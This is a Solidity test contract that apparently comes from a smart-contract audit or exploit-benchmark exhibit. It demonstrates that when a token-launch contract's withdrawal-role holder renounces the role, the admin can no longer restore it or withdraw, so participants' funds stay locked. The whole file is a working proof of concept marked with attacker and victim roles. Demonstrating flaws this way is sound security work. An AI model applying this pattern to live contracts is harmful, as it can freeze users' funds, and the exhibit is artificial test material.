// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.22;

import "./ExhibitHarness.sol";
import "../../src/Launch.sol";
import "../../src/Types.sol";

contract Exploit_14_L00_r2 is ExhibitHarness {
    function _createFinalizedGroup() private returns (bytes32 groupId) {
        groupId = keccak256("exploitGroup");
        uint256 dec = 10 ** launch.tokenDecimals();
        CurrencyConfig memory cfg = CurrencyConfig({tokenPriceBps: 1 * dec, isEnabled: true});
        LaunchGroupSettings memory settings = LaunchGroupSettings({
            finalizesAtParticipation: true,
            startsAt: block.timestamp,
            endsAt: block.timestamp + 1 days,
            maxTokenAllocation: 10000 * dec,
            minTokenAmountPerUser: 500 * dec,
            maxTokenAmountPerUser: 3000 * dec,
            status: LaunchGroupStatus.ACTIVE
        });
        vm.prank(manager);
        launch.createLaunchGroup(groupId, address(currency), cfg, settings);
    }

    function _participate(bytes32 groupId) private {
        uint256 tokenAmount = 1000 * 10 ** launch.tokenDecimals();
        ParticipationRequest memory req = ParticipationRequest({
            chainId: block.chainid,
            launchId: testLaunchId,
            launchGroupId: groupId,
            launchParticipationId: keccak256("exploitParticipation"),
            userId: keccak256("exploitUser"),
            userAddress: user1,
            tokenAmount: tokenAmount,
            currency: address(currency),
            requestExpiresAt: block.timestamp + 1 hours
        });
        bytes memory sig = _signRequest(abi.encode(req));
        uint256 currencyAmount = _getCurrencyAmount(groupId, address(currency), tokenAmount);
        vm.startPrank(user1);
        currency.approve(address(launch), currencyAmount);
        launch.participate(req, sig);
        vm.stopPrank();
    }

    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_admin_action", 1);
        _protocol(address(launch));
        _attacker(testWithdrawalAddress);
        _victim(user1);
        _measureToken(address(currency));

        bytes32 groupId = _createFinalizedGroup();
        _participate(groupId);

        vm.prank(manager);
        launch.setLaunchGroupStatus(groupId, LaunchGroupStatus.COMPLETED);

        uint256 withdrawable = launch.getWithdrawableAmountByCurrency(address(currency));
        assertGt(withdrawable, 0);

        address wd = testWithdrawalAddress;
        vm.prank(wd);
        launch.renounceRole(launch.WITHDRAWAL_ROLE(), wd);
        assertFalse(launch.hasRole(launch.WITHDRAWAL_ROLE(), wd));

        address newWd = address(0xBEEF);

        vm.prank(admin.addr);
        vm.expectRevert();
        launch.grantRole(launch.WITHDRAWAL_ROLE(), newWd);

        vm.prank(admin.addr);
        vm.expectRevert();
        launch.setWithdrawalAddress(newWd);

        vm.prank(admin.addr);
        vm.expectRevert();
        launch.withdraw(address(currency), withdrawable);

        assertEq(launch.getWithdrawableAmountByCurrency(address(currency)), withdrawable);
    }
}
